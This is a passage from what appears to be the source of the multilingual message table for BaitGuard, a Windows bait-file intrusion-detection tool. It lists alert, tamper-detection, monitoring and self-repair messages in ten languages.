    ("Kopierprogramm {0} war schon beendet - Starter wird gestoppt: {1} (PID {2})", "Copy tool {0} had already exited - stopping the program that started it: {1} (PID {2})", "La herramienta de copia {0} ya había terminado - deteniendo su iniciador: {1} (PID {2})", "L'outil de copie {0} était déjà terminé - arrêt de son lanceur : {1} (PID {2})", "Lo strumento di copia {0} era già terminato - arresto del programma che l'ha avviato: {1} (PID {2})", "Kopieerprogramma {0} was al beëindigd - het programma dat het startte wordt gestopt: {1} (PID {2})", "A ferramenta de cópia {0} já tinha terminado - parando o iniciador: {1} (PID {2})", "Narzędzie kopiujące {0} już się zakończył - zatrzymywanie programu startowego: {1} (PID {2})", "Kopyalama aracı {0} zaten kapanmıştı - başlatıcısı durduruluyor: {1} (PID {2})", "Программа копирования {0} уже завершился - останавливается запустившая его программа: {1} (PID {2})"),
    ("startete ein anderes Programm - repariert", "started another program - repaired", "iniciaba otro programa - reparado", "lançait un autre programme - réparé", "avviava un altro programma - riparato", "startte een ander programma - hersteld", "iniciava outro programa - reparado", "uruchamiał inny program - naprawiono", "başka bir program başlatıyordu - onarıldı", "запускал другую программу - исправлено"),
    ("Sysmon-Regeln nicht aktualisiert: {0}", "Sysmon rules not updated: {0}", "Reglas de Sysmon no actualizadas: {0}", "Règles Sysmon non mises à jour : {0}", "Regole Sysmon non aggiornate: {0}", "Sysmon-regels niet bijgewerkt: {0}", "Regras do Sysmon não atualizadas: {0}", "Reguły Sysmon nie zaktualizowane: {0}", "Sysmon kuralları güncellenmedi: {0}", "Правила Sysmon не обновлены: {0}"),
    ("Alte Internet-Sperre aufgehoben: {0}", "Old internet block lifted: {0}", "Bloqueo de Internet antiguo levantado: {0}", "Ancien blocage Internet levé : {0}", "Vecchio blocco Internet rimosso: {0}", "Oude internetblokkering opgeheven: {0}", "Bloqueio de internet antigo removido: {0}", "Stara blokada internetu zniesiona: {0}", "Eski internet engeli kaldırıldı: {0}", "Старая блокировка интернета снята: {0}"),
    ("Prozessschutz nicht gesetzt", "process protection not set", "protección del proceso no establecida",
     "protection du processus non définie", "protezione del processo non impostata", "procesbeveiliging niet ingesteld",
     "proteção do processo não definida", "ochrona procesu nie ustawiona", "işlem koruması ayarlanmadı",
     "защита процесса не установлена"),
    ("Zwischenablage-Besitzer: {0} (PID {1})", "clipboard owner: {0} (PID {1})", "propietario del portapapeles: {0} (PID {1})",
     "propriétaire du presse-papiers : {0} (PID {1})", "proprietario degli appunti: {0} (PID {1})",
     "eigenaar klembord: {0} (PID {1})", "dono da área de transferência: {0} (PID {1})", "właściciel schowka: {0} (PID {1})",
     "pano sahibi: {0} (PID {1})", "владелец буфера обмена: {0} (PID {1})"),
    ("Meldefenster", "message window", "ventana de aviso", "fenêtre d'alerte", "finestra di avviso", "meldingsvenster",
     "janela de aviso", "okno komunikatu", "uyarı penceresi", "окно сообщения"),
    ("ist seit dem letzten BaitGuard-Start noch eingefroren", "is still frozen since BaitGuard last started",
     "sigue congelado desde el último inicio de BaitGuard", "est toujours gelé depuis le dernier démarrage de BaitGuard",
     "è ancora congelato dall'ultimo avvio di BaitGuard", "is nog bevroren sinds de laatste start van BaitGuard",
     "continua congelado desde o último início do BaitGuard", "jest nadal zamrożony od ostatniego uruchomienia BaitGuard",
     "BaitGuard'ın son başlatılmasından beri hâlâ dondurulmuş", "всё ещё заморожен с последнего запуска BaitGuard"),
    # ---- baits
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt, das Original wird weiter an seiner Datei-ID erkannt",
     "bait was missing (moved/deleted) - planted again, the original is still recognised by its file ID",
     "el cebo faltaba (movido/eliminado) - colocado de nuevo, el original se sigue reconociendo por su ID de archivo",
     "l'appât manquait (déplacé/supprimé) - replacé, l'original reste reconnu par son ID de fichier",
     "l'esca mancava (spostata/eliminata) - riposizionata, l'originale è ancora riconosciuto dal suo ID file",
     "lokbestand ontbrak (verplaatst/verwijderd) - opnieuw geplaatst, het origineel wordt nog herkend aan zijn bestands-ID",
     "a isca estava faltando (movida/excluída) - colocada de novo, a original continua reconhecida pelo ID do arquivo",
     "brakowało przynęty (przeniesiona/usunięta) - umieszczona ponownie, oryginał nadal jest rozpoznawany po ID pliku",
     "yem eksikti (taşındı/silindi) - yeniden yerleştirildi, orijinali dosya kimliğinden tanınmaya devam ediyor",
     "приманка пропала (перемещена/удалена) - размещена заново, оригинал по-прежнему распознаётся по ID файла"),
    ("Koeder fehlte (verschoben/geloescht) - neu ausgelegt", "bait was missing (moved/deleted) - planted again",
     "el cebo faltaba (movido/eliminado) - colocado de nuevo", "l'appât manquait (déplacé/supprimé) - replacé",
     "l'esca mancava (spostata/eliminata) - riposizionata", "lokbestand ontbrak (verplaatst/verwijderd) - opnieuw geplaatst",
     "a isca estava faltando (movida/excluída) - colocada de novo",
     "brakowało przynęty (przeniesiona/usunięta) - umieszczona ponownie", "yem eksikti (taşındı/silindi) - yeniden yerleştirildi",
     "приманка пропала (перемещена/удалена) - размещена заново"),
    ("Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - Angriff? Koeder wird nicht mehr angefasst",
     "bait folder was replaced by a link (junction) - attack? The bait is no longer touched",
     "la carpeta del cebo fue reemplazada por un enlace (junction) - ¿ataque? El cebo ya no se toca",
     "le dossier de l'appât a été remplacé par un lien (junction) - attaque ? L'appât n'est plus touché",
     "la cartella dell'esca è stata sostituita da un collegamento (junction) - attacco? L'esca non viene più toccata",
     "map van het lokbestand is vervangen door een koppeling (junction) - aanval? Het lokbestand wordt niet meer aangeraakt",
     "a pasta da isca foi substituída por um link (junction) - ataque? A isca não é mais tocada",
     "folder przynęty zastąpiono łączem (junction) - atak? Przynęta nie jest już dotykana",
     "yem klasörü bir bağlantıyla (junction) değiştirildi - saldırı mı? Yeme artık dokunulmuyor",
     "папку приманки заменили ссылкой (junction) - атака? Приманка больше не трогается"),
    ("gehoert jetzt einem echten Programm - Koeder dort entfernt", "now belongs to a real program - bait removed there",
     "ahora pertenece a un programa real - cebo eliminado allí",
     "appartient maintenant à un vrai programme - appât retiré à cet endroit",
     "ora appartiene a un programma reale - esca rimossa da lì", "hoort nu bij een echt programma - lokbestand daar verwijderd",
     "agora pertence a um programa real - isca removida de lá", "należy teraz do prawdziwego programu - przynęta stamtąd usunięta",
     "artık gerçek bir programa ait - oradaki yem kaldırıldı", "теперь принадлежит настоящей программе - приманка оттуда удалена"),
    ("Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", "bait lock/auditing was removed - restored",
     "el bloqueo/la supervisión del cebo se había quitado - restablecido",
     "le verrou/la surveillance de l'appât avait été retiré - rétabli",
     "il blocco/monitoraggio dell'esca era stato rimosso - ripristinato",
     "blokkering/bewaking van het lokbestand was verwijderd - opnieuw ingesteld",
     "o bloqueio/monitoramento da isca tinha sido removido - restaurado", "blokadę/monitorowanie przynęty usunięto - przywrócono",
     "yemin kilidi/izlemesi kaldırılmıştı - yeniden ayarlandı", "блокировка/наблюдение приманки было снято - восстановлено"),
    ("Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen",
     "the folder of your own bait no longer exists - bait removed from the list",
     "la carpeta de tu cebo ya no existe - cebo quitado de la lista",
     "le dossier de votre appât n'existe plus - appât retiré de la liste",
     "la cartella della tua esca non esiste più - esca tolta dall'elenco",
     "map van je eigen lokbestand bestaat niet meer - lokbestand uit de lijst gehaald",
     "a pasta da sua isca não existe mais - isca retirada da lista",
     "folder twojej przynęty już nie istnieje - przynętę usunięto z listy",
     "kendi yeminin klasörü artık yok - yem listeden çıkarıldı", "папки вашей приманки больше нет - приманка убрана из списка"),
    ("Eigener Koeder angelegt: ", "Custom bait created: ", "Cebo propio creado: ", "Appât personnel créé : ",
     "Esca personale creata: ", "Eigen lokbestand aangemaakt: ", "Isca própria criada: ", "Utworzono własną przynętę: ",
     "Kendi yemin oluşturuldu: ", "Создана своя приманка: "),
    ("Koeder vom Benutzer entfernt: ", "Bait removed by the user: ", "Cebo eliminado por el usuario: ",
     "Appât supprimé par l'utilisateur : ", "Esca rimossa dall'utente: ", "Lokbestand door de gebruiker verwijderd: ",
     "Isca removida pelo usuário: ", "Przynęta usunięta przez użytkownika: ", "Yem kullanıcı tarafından kaldırıldı: ",
     "Приманка удалена пользователем: "),
    ("Koeder {0} nicht ausgelegt: ", "Bait {0} not planted: ", "Cebo {0} no colocado: ", "Appât {0} non placé : ",
     "Esca {0} non posizionata: ", "Lokbestand {0} niet geplaatst: ", "Isca {0} não colocada: ",
     "Nie umieszczono przynęty {0}: ", "Yem {0} yerleştirilemedi: ", "Приманка {0} не размещена: "),
    ("Koeder-Aenderung fehlgeschlagen: ", "Bait change failed: ", "Error al cambiar el cebo: ",
     "Échec de la modification de l'appât : ", "Modifica dell'esca non riuscita: ", "Wijziging van lokbestand mislukt: ",
     "Falha ao alterar a isca: ", "Zmiana przynęty nie powiodła się: ", "Yem değişikliği başarısız: ",
     "Не удалось изменить приманку: "),
    ("Test abgebrochen - verdaechtiger Koederpfad: ", "Test cancelled - suspicious bait path: ",
     "Prueba cancelada - ruta de cebo sospechosa: ", "Test annulé - chemin d'appât suspect : ",
     "Test annullato - percorso dell'esca sospetto: ", "Test afgebroken - verdacht pad van lokbestand: ",
     "Teste cancelado - caminho de isca suspeito: ", "Test przerwany - podejrzana ścieżka przynęty: ",
     "Test iptal edildi - şüpheli yem yolu: ", "Тест отменён - подозрительный путь приманки: "),
    ("Gestartet, {0} Koeder", "Started, {0} baits", "Iniciado, {0} cebos", "Démarré, {0} appâts", "Avviato, {0} esche",
     "Gestart, {0} lokbestanden", "Iniciado, {0} iscas", "Uruchomiono, przynęty: {0}", "Başlatıldı, {0} yem",
     "Запущено, приманок: {0}"),
    ("Datenordner gehoerte nicht Administratoren - Inhalt wird verworfen (moegliche Vorab-Manipulation)",
     "Data folder was not owned by Administrators - content discarded (possible prior tampering)",
     "La carpeta de datos no pertenecía a Administradores - se descarta el contenido (posible manipulación previa)",
     "Le dossier de données n'appartenait pas aux Administrateurs - contenu supprimé (manipulation préalable possible)",
     "La cartella dati non apparteneva agli Amministratori - contenuto scartato (possibile manomissione precedente)",
     "Gegevensmap was geen eigendom van Administrators - inhoud verwijderd (mogelijke eerdere manipulatie)",
     "A pasta de dados não pertencia aos Administradores - conteúdo descartado (possível adulteração prévia)",
     "Folder danych nie należał do Administratorów - zawartość odrzucono (możliwa wcześniejsza manipulacja)",
     "Veri klasörü Yöneticiler'e ait değildi - içerik atıldı (önceden kurcalanmış olabilir)",
     "Папка данных не принадлежала администраторам - содержимое удалено (возможна предварительная подмена)"),
    # ---- monitoring and self-check
    ("war ausgeschaltet - wieder eingeschaltet", "was turned off - turned back on", "estaba desactivada - activada de nuevo",
     "était désactivé - réactivé", "era disattivato - riattivato", "was uitgeschakeld - weer ingeschakeld",
     "estava desligada - ligada novamente", "była wyłączona - ponownie włączona", "kapatılmıştı - yeniden açıldı",
     "было выключено - снова включено"),
    ("Sauber-beendet-Markierung gefaelscht: BaitGuard wurde abgeschossen - wird neu gestartet",
     "Clean-exit marker forged: BaitGuard was killed - restarting", "Marca de cierre limpio falsificada: BaitGuard fue cerrado a la fuerza - reiniciando",
     "Marque d'arrêt propre falsifiée : BaitGuard a été tué - redémarrage", "Segno di uscita pulita falsificato: BaitGuard è stato terminato - riavvio",
     "Markering netjes afgesloten vervalst: BaitGuard is afgeschoten - wordt herstart", "Marca de saída limpa falsificada: o BaitGuard foi terminado - a reiniciar",
     "Znacznik czystego wyjścia podrobiony: BaitGuard został zabity - ponowne uruchomienie", "Temiz çıkış işareti sahte: BaitGuard sonlandırıldı - yeniden başlatılıyor",
     "Метка чистого выхода подделана: BaitGuard был убит - перезапуск"),
    ("war ausgeschaltet oder veraendert - vom Waechter repariert", "was turned off or changed - repaired by the watch service",
     "estaba desactivada o modificada - reparada por el vigilante", "était désactivée ou modifiée - réparée par le gardien",
     "era disattivata o modificata - riparata dal guardiano", "was uitgeschakeld of gewijzigd - hersteld door de bewaker",
     "estava desligada ou alterada - reparada pelo vigia", "była wyłączona lub zmieniona - naprawiona przez strażnika",
     "kapatılmış veya değiştirilmişti - bekçi tarafından onarıldı", "была выключена или изменена - восстановлена сторожем"),
    ("Autostart-Aufgabe nicht repariert: {0}", "Autostart task not repaired: {0}",
     "Tarea de inicio automático no reparada: {0}", "Tâche de démarrage automatique non réparée : {0}",
     "Attività di avvio automatico non riparata: {0}", "Autostart-taak niet hersteld: {0}",
     "Tarefa de inicialização automática não reparada: {0}", "Zadanie autostartu nie zostało naprawione: {0}",
     "Otomatik başlatma görevi onarılmadı: {0}", "Задача автозапуска не восстановлена: {0}"),
    ("Fenster laedt nicht (WebView2) - Schutz laeuft trotzdem", "Window does not load (WebView2) - protection keeps running",
     "La ventana no carga (WebView2) - la protección sigue activa", "La fenêtre ne se charge pas (WebView2) - la protection continue",
     "La finestra non si carica (WebView2) - la protezione resta attiva", "Venster laadt niet (WebView2) - bescherming blijft actief",
     "A janela não carrega (WebView2) - a proteção continua ativa", "Okno się nie ładuje (WebView2) - ochrona nadal działa",
     "Pencere yüklenmiyor (WebView2) - koruma çalışmaya devam ediyor", "Окно не загружается (WebView2) - защита продолжает работать"),
    ("Autostart-Aufgabe war geloescht, aus oder umgelenkt - vom Waechter repariert",
     "Autostart task was deleted, off or redirected - repaired by the watch service",
     "La tarea de inicio automático estaba borrada, desactivada o redirigida - reparada por el vigilante",
     "La tâche de démarrage automatique était supprimée, désactivée ou détournée - réparée par le gardien",
     "L'attività di avvio automatico era eliminata, disattivata o deviata - riparata dal guardiano",
     "Autostart-taak was verwijderd, uit of omgeleid - hersteld door de bewaker",
     "A tarefa de inicialização automática estava apagada, desligada ou redirecionada - reparada pelo vigia",
     "Zadanie autostartu było usunięte, wyłączone lub przekierowane - naprawione przez strażnika",
     "Otomatik başlatma görevi silinmiş, kapatılmış veya yönlendirilmişti - bekçi tarafından onarıldı",
     "Задача автозапуска была удалена, выключена или перенаправлена - восстановлена сторожем"),
    ("Windows meldet ab oder faehrt herunter - BaitGuard beendet sich sauber",
     "Windows is logging off or shutting down - BaitGuard exits cleanly",
     "Windows cierra la sesión o se apaga - BaitGuard se cierra correctamente",
     "Windows ferme la session ou s'arrête - BaitGuard se ferme proprement",
     "Windows si disconnette o si spegne - BaitGuard si chiude correttamente",
     "Windows meldt af of sluit af - BaitGuard sluit netjes af",
     "O Windows termina a sessão ou desliga-se - o BaitGuard fecha corretamente",
     "Windows wylogowuje lub wyłącza się - BaitGuard kończy pracę poprawnie",
     "Windows oturumu kapatıyor veya kapanıyor - BaitGuard düzgünce kapanıyor",
     "Windows завершает сеанс или выключается - BaitGuard корректно завершает работу"),
    ("Autostart-Aufgabe fehlt oder ist umgelenkt, keine gueltige Sicherung",
     "Autostart task missing or redirected, no valid backup",
     "Falta la tarea de inicio automático o está redirigida, sin copia válida",
     "Tâche de démarrage automatique absente ou détournée, aucune sauvegarde valide",
     "Attività di avvio automatico mancante o deviata, nessuna copia valida",
     "Autostart-taak ontbreekt of is omgeleid, geen geldige back-up",
     "Tarefa de inicialização automática ausente ou redirecionada, sem cópia válida",
     "Brak zadania autostartu lub jest przekierowane, brak ważnej kopii",
     "Otomatik başlatma görevi yok veya yönlendirilmiş, geçerli yedek yok",
     "Задача автозапуска отсутствует или перенаправлена, нет годной копии"),
    ("Fenster wurde gar nicht erstellt", "Window was not created at all", "La ventana ni siquiera se creó",
     "La fenêtre n'a même pas été créée", "La finestra non è stata nemmeno creata", "Venster is helemaal niet aangemaakt",
     "A janela nem sequer foi criada", "Okno w ogóle nie zostało utworzone", "Pencere hiç oluşturulmadı",
     "Окно вообще не было создано"),
    ("Fenster (WebView2): {0}", "Window (WebView2): {0}", "Ventana (WebView2): {0}", "Fenêtre (WebView2) : {0}",
     "Finestra (WebView2): {0}", "Venster (WebView2): {0}", "Janela (WebView2): {0}", "Okno (WebView2): {0}",
     "Pencere (WebView2): {0}", "Окно (WebView2): {0}"),
    ("Abgezweigte Passwortdatenbank in Quarantaene verschoben", "Copied password database moved to quarantine",
     "Base de datos de contraseñas copiada movida a cuarentena",
     "Base de mots de passe copiée déplacée en quarantaine",
     "Database di password copiato spostato in quarantena",
     "Gekopieerde wachtwoorddatabase naar quarantaine verplaatst",
     "Base de dados de senhas copiada movida para a quarentena",
     "Skopiowana baza haseł przeniesiona do kwarantanny",
     "Kopyalanan şifre veritabanı karantinaya taşındı",
     "Скопированная база паролей перемещена в карантин"),
    ("kopiert Passwoerter/Cookies mit einem Kopierprogramm", "copies passwords/cookies with a copy tool",
     "copia contraseñas/cookies con una herramienta de copia", "copie des mots de passe/cookies avec un outil de copie",
     "copia password/cookie con uno strumento di copia", "kopieert wachtwoorden/cookies met een kopieerprogramma",
     "copia senhas/cookies com uma ferramenta de cópia", "kopiuje hasła/pliki cookie narzędziem do kopiowania",
     "bir kopyalama aracıyla şifreleri/çerezleri kopyalıyor", "копирует пароли/cookie программой копирования"),
    ("laeuft nicht - BaitGuard ist blind", "is not running - BaitGuard is blind", "no está en marcha - BaitGuard está ciego",
     "ne fonctionne pas - BaitGuard est aveugle", "non è in esecuzione - BaitGuard è cieco", "draait niet - BaitGuard is blind",
     "não está em execução - o BaitGuard está cego", "nie działa - BaitGuard jest ślepy", "çalışmıyor - BaitGuard kör",
     "не работает - BaitGuard ничего не видит"),
    ("laeuft nicht mehr - Prozess-Ueberwachung ist blind (Angriff?)", "stopped running - process monitoring is blind (attack?)",
     "ya no está en marcha - la supervisión de procesos está ciega (¿ataque?)",
     "ne fonctionne plus - la surveillance des processus est aveugle (attaque ?)",
     "non è più in esecuzione - il monitoraggio dei processi è cieco (attacco?)",
     "draait niet meer - procesbewaking is blind (aanval?)",
     "parou de executar - o monitoramento de processos está cego (ataque?)",
     "przestał działać - monitorowanie procesów jest ślepe (atak?)", "artık çalışmıyor - işlem izleme kör (saldırı mı?)",
     "больше не работает - наблюдение за процессами ослепло (атака?)"),
    ("wurde von aussen geaendert - zurueckgesetzt", "was changed from outside - restored", "fue modificado desde fuera - restablecido",
     "a été modifié de l'extérieur - rétabli", "è stato modificato dall'esterno - ripristinato",
     "is van buitenaf gewijzigd - teruggezet", "foi alterado de fora - restaurado", "został zmieniony z zewnątrz - przywrócono",
     "dışarıdan değiştirildi - geri alındı", "изменён извне - восстановлен"),
    ("Windows-Ereignisprotokoll-Dienst", "Windows Event Log service", "Servicio Registro de eventos de Windows",
     "Service Journal d'événements Windows", "Servizio Registro eventi di Windows", "Windows-gebeurtenislogboekservice",
     "Serviço Log de Eventos do Windows", "Usługa Dziennik zdarzeń systemu Windows", "Windows Olay Günlüğü hizmeti",
     "Служба журнала событий Windows"),
    ("war kurz unterbrochen - neu verbunden", "was briefly interrupted - reconnected", "se interrumpió brevemente - reconectado",
     "a été brièvement interrompue - reconnectée", "è stato interrotto brevemente - riconnesso",
     "was even onderbroken - opnieuw verbonden", "foi interrompido brevemente - reconectado",
     "zostało na chwilę przerwane - połączono ponownie", "kısa süre kesildi - yeniden bağlandı",
     "ненадолго прерывалось - подключено заново"),
    ("war geloescht - wieder eingerichtet", "was deleted - set up again", "había sido eliminado - configurado de nuevo",
     "avait été supprimé - recréé", "era stato eliminato - ricreato", "was verwijderd - opnieuw ingesteld",
     "tinha sido excluído - configurado novamente", "został usunięty - skonfigurowano ponownie", "silinmişti - yeniden kuruldu",
     "был удалён - настроен заново"),
    ("BaitGuard-Autostart", "BaitGuard autostart", "Inicio automático de BaitGuard", "Démarrage automatique de BaitGuard",
     "Avvio automatico di BaitGuard", "BaitGuard-autostart", "Inicialização automática do BaitGuard", "Autostart BaitGuard",
     "BaitGuard otomatik başlatma", "Автозапуск BaitGuard"),
    ("wurde um ca. {0} Uhr unerwartet beendet (abgemeldet? sonst hat es jemand abgeschossen)",
     "was closed unexpectedly at about {0} (signed out? otherwise someone killed it)",
     "se cerró inesperadamente hacia las {0} (¿cerraste sesión? si no, alguien lo finalizó)",
     "a été arrêté de façon inattendue vers {0} (déconnexion ? sinon quelqu'un l'a tué)",
     "è stato chiuso inaspettatamente verso le {0} (disconnessione? altrimenti qualcuno lo ha terminato)",
     "is rond {0} onverwacht afgesloten (afgemeld? anders heeft iemand het beëindigd)",
     "foi fechado inesperadamente por volta das {0} (saiu da sessão? senão alguém o encerrou)",
     "został nieoczekiwanie zamknięty około {0} (wylogowanie? inaczej ktoś go zabił)",
     "{0} civarında beklenmedik şekilde kapandı (oturum mu kapatıldı? değilse biri sonlandırdı)",
     "неожиданно завершился около {0} (выход из системы? иначе его кто-то убил)"),
    ("wurde geaendert (evtl. abgeschaltet)", "was changed (maybe turned off)", "fue modificada (quizá desactivada)",
     "a été modifiée (peut-être désactivée)", "è stata modificata (forse disattivata)", "is gewijzigd (mogelijk uitgeschakeld)",
     "foi alterada (talvez desligada)", "została zmieniona (może wyłączona)", "değiştirildi (kapatılmış olabilir)",
     "изменён (возможно, отключён)"),
    ("wurde geloescht - jemand verwischt Spuren", "was cleared - someone is covering tracks", "fue borrado - alguien está borrando huellas",
     "a été effacé - quelqu'un efface ses traces", "è stato cancellato - qualcuno sta cancellando le tracce",
     "is gewist - iemand wist zijn sporen", "foi apagado - alguém está apagando rastros", "został wyczyszczony - ktoś zaciera ślady",
     "silindi - biri izlerini siliyor", "очищен - кто-то заметает следы"),
    ("Windows-Dateiueberwachung", "Windows file auditing", "Auditoría de archivos de Windows", "Audit des fichiers Windows",
     "Controllo file di Windows", "Windows-bestandscontrole", "Auditoria de arquivos do Windows", "Inspekcja plików Windows",
     "Windows dosya denetimi", "Аудит файлов Windows"),
    ("Windows-Sicherheitsprotokoll", "Windows security log", "Registro de seguridad de Windows", "Journal de sécurité Windows",
     "Registro di sicurezza di Windows", "Windows-beveiligingslogboek", "Log de segurança do Windows", "Dziennik zabezpieczeń Windows",
     "Windows güvenlik günlüğü", "Журнал безопасности Windows"),
    ("Ueberwachung", "Monitoring", "Supervisión", "Surveillance", "Monitoraggio", "Bewaking", "Monitoramento", "Monitorowanie",
     "İzleme", "Мониторинг"),
    ("Ueberwachung fuer {0} nicht moeglich: ", "Monitoring of {0} not possible: ", "No es posible supervisar {0}: ",
     "Surveillance de {0} impossible : ", "Monitoraggio di {0} non possibile: ", "Bewaking van {0} niet mogelijk: ",
     "Não é possível monitorar {0}: ", "Monitorowanie {0} niemożliwe: ", "{0} izlenemiyor: ", "Наблюдение за {0} невозможно: "),
    ("Ueberwachung von {0} nicht entfernt: ", "Monitoring of {0} not removed: ", "Supervisión de {0} no eliminada: ",
     "Surveillance de {0} non retirée : ", "Monitoraggio di {0} non rimosso: ", "Bewaking van {0} niet verwijderd: ",
     "Monitoramento de {0} não removido: ", "Nie usunięto monitorowania {0}: ", "{0} izlemesi kaldırılamadı: ",
     "Наблюдение за {0} не снято: "),
    ("Selbstpruefung fehlgeschlagen: ", "Self-check failed: ", "Error en la autocomprobación: ", "Échec de l'autovérification : ",
     "Autocontrollo non riuscito: ", "Zelfcontrole mislukt: ", "Falha na autoverificação: ", "Samokontrola nie powiodła się: ",
     "Öz denetim başarısız: ", "Ошибка самопроверки: "),
    ("Zusatzpruefung fehlgeschlagen: ", "Additional check failed: ", "Error en la comprobación adicional: ",
     "Échec de la vérification supplémentaire : ", "Controllo aggiuntivo non riuscito: ", "Extra controle mislukt: ",
     "Falha na verificação adicional: ", "Dodatkowe sprawdzanie nie powiodło się: ", "Ek denetim başarısız: ",
     "Ошибка дополнительной проверки: "),
    ("CPU-Stichprobe: ", "CPU sample: ", "Muestra de CPU: ", "Échantillon CPU : ", "Campione CPU: ", "CPU-steekproef: ",
     "Amostra de CPU: ", "Próbka CPU: ", "CPU örneği: ", "Выборка ЦП: "),
    ("CPU-Bericht fehlgeschlagen: ", "CPU report failed: ", "Informe de CPU fallido: ", "Échec du rapport CPU : ",
     "Rapporto CPU non riuscito: ", "CPU-rapport mislukt: ", "Relatório de CPU falhou: ", "Raport CPU nieudany: ",
     "CPU raporu başarısız: ", "Отчёт ЦП не удался: "),
    ("Waechter-Dienst neu eingerichtet ({0} s)", "Watch service set up again ({0} s)", "Servicio vigilante reconfigurado ({0} s)",
     "Service gardien réinstallé ({0} s)", "Servizio guardiano reinstallato ({0} s)", "Bewakerdienst opnieuw ingericht ({0} s)",
     "Serviço vigia reinstalado ({0} s)", "Usługa strażnika skonfigurowana ponownie ({0} s)", "Bekçi hizmeti yeniden kuruldu ({0} s)",
     "Служба-сторож создана заново ({0} с)"),
    ("Waechter-Dienst nicht neu einrichtbar ({0} s)", "Watch service could not be set up again ({0} s)",
     "No se pudo reconfigurar el servicio vigilante ({0} s)", "Impossible de réinstaller le service gardien ({0} s)",
     "Impossibile reinstallare il servizio guardiano ({0} s)", "Bewakerdienst kon niet opnieuw worden ingericht ({0} s)",
     "Não foi possível reinstalar o serviço vigia ({0} s)", "Nie można ponownie skonfigurować usługi strażnika ({0} s)",
     "Bekçi hizmeti yeniden kurulamadı ({0} s)", "Не удалось создать службу-сторож заново ({0} с)"),
    ("Ueberwachungs-Einstellung nicht gesichert: ", "Audit setting not saved: ", "Configuración de auditoría no guardada: ",
     "Paramètre d'audit non sauvegardé : ", "Impostazione di controllo non salvata: ", "Controle-instelling niet opgeslagen: ",
     "Definição de auditoria não guardada: ", "Ustawienie inspekcji nie zapisane: ", "Denetim ayarı kaydedilmedi: ",
     "Настройка аудита не сохранена: "),
    ("auditpol zuruecksetzen fehlgeschlagen: ", "Resetting auditpol failed: ", "Error al restablecer auditpol: ",
     "Échec de la réinitialisation d'auditpol : ", "Ripristino di auditpol non riuscito: ", "auditpol terugzetten mislukt: ",
     "Falha ao redefinir o auditpol: ", "Nie udało się zresetować auditpol: ", "auditpol sıfırlanamadı: ",
     "Не удалось сбросить auditpol: "),
    ("Fehler beim Nachmelden: ", "Error while reporting missed events: ", "Error al notificar eventos perdidos: ",
     "Erreur lors du signalement des événements manqués : ", "Errore nella segnalazione degli eventi persi: ",
     "Fout bij het melden van gemiste gebeurtenissen: ", "Erro ao notificar eventos perdidos: ",
     "Błąd podczas zgłaszania pominiętych zdarzeń: ", "Kaçırılan olaylar bildirilirken hata: ",
     "Ошибка при передаче пропущенных событий: "),
    ("Nachmelden fehlgeschlagen: ", "Reporting missed events failed: ", "Fallo al notificar eventos perdidos: ",
     "Échec du signalement des événements manqués : ", "Segnalazione degli eventi persi non riuscita: ",
     "Melden van gemiste gebeurtenissen mislukt: ", "Falha ao notificar eventos perdidos: ",
     "Zgłaszanie pominiętych zdarzeń nie powiodło się: ", "Kaçırılan olaylar bildirilemedi: ",
     "Не удалось передать пропущенные события: "),
    ("Fehler im Ereignis-Handler: ", "Error in event handler: ", "Error en el controlador de eventos: ",
     "Erreur dans le gestionnaire d'événements : ", "Errore nel gestore eventi: ", "Fout in gebeurtenisverwerking: ",
     "Erro no manipulador de eventos: ", "Błąd w obsłudze zdarzeń: ", "Olay işleyicisinde hata: ", "Ошибка в обработчике событий: "),
    ("Ereignisse (10 min): ", "Events (10 min): ", "Eventos (10 min): ", "Événements (10 min) : ", "Eventi (10 min): ",
     "Gebeurtenissen (10 min): ", "Eventos (10 min): ", "Zdarzenia (10 min): ", "Olaylar (10 dk): ", "События (10 мин): "),
    ("Haengende/angehaltene Instanz (PID {0}) ersetzt - Schutz uebernimmt diese Instanz",
     "Hung/suspended instance (PID {0}) replaced - this instance takes over protection",
     "Instancia bloqueada/suspendida (PID {0}) reemplazada - esta instancia asume la protección",
     "Instance bloquée/suspendue (PID {0}) remplacée - cette instance prend le relais de la protection",
     "Istanza bloccata/sospesa (PID {0}) sostituita - questa istanza assume la protezione",
     "Vastgelopen/gepauzeerde instantie (PID {0}) vervangen - deze instantie neemt de beveiliging over",
     "Instância travada/suspensa (PID {0}) substituída - esta instância assume a proteção",
     "Zawieszona/wstrzymana instancja (PID {0}) zastąpiona - ta instancja przejmuje ochronę",
     "Takılan/askıya alınan örnek (PID {0}) değiştirildi - korumayı bu örnek devralıyor",
     "Зависший/приостановленный экземпляр (PID {0}) заменён - защиту берёт этот экземпляр"),
    ("Startzeit: Schutz aktiv nach ", "Startup time: protection active after ", "Tiempo de inicio: protección activa tras ",
     "Temps de démarrage : protection active après ", "Tempo di avvio: protezione attiva dopo ",
     "Opstarttijd: bescherming actief na ", "Tempo de inicialização: proteção ativa após ", "Czas startu: ochrona aktywna po ",
     "Başlangıç süresi: koruma etkin, süre ", "Время запуска: защита активна через "),
    (" s, Dashboard bereit nach ", " s, dashboard ready after ", " s, panel listo tras ", " s, tableau de bord prêt après ",
     " s, dashboard pronta dopo ", " s, dashboard klaar na ", " s, painel pronto após ", " s, panel gotowy po ",
     " sn, panel hazır, süre ", " с, панель готова через "),
    # ---- event and report words
    ("Info", "Info", "Info", "Info", "Info", "Info", "Info", "Info", "Bilgi", "Инфо"),
    ("INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "INFO", "BİLGİ", "ИНФО"),
    ("ABGEWEHRT", "BLOCKED", "BLOQUEADO", "BLOQUÉ", "BLOCCATO", "AFGEWEERD", "BLOQUEADO", "ZABLOKOWANO", "ENGELLENDİ",
     "ОТРАЖЕНО"),
    ("MANIPULATION", "TAMPERING", "MANIPULACIÓN", "MANIPULATION", "MANOMISSIONE", "MANIPULATIE", "ADULTERAÇÃO",
     "MANIPULACJA", "KURCALAMA", "ВМЕШАТЕЛЬСТВО"),
    (") hat ", "): ", "): ", ") : ", "): ", "): ", "): ", "): ", "): ", "): "),
    (" - Reaktion ", " - reaction ", " - reacción ", " - réaction ", " - reazione ", " - reactie ", " - reação ",
     " - reakcja ", " - tepki ", " - реакция "),
    (" (immer erlaubt)", " (always allowed)", " (siempre permitido)", " (toujours autorisé)", " (sempre consentito)",
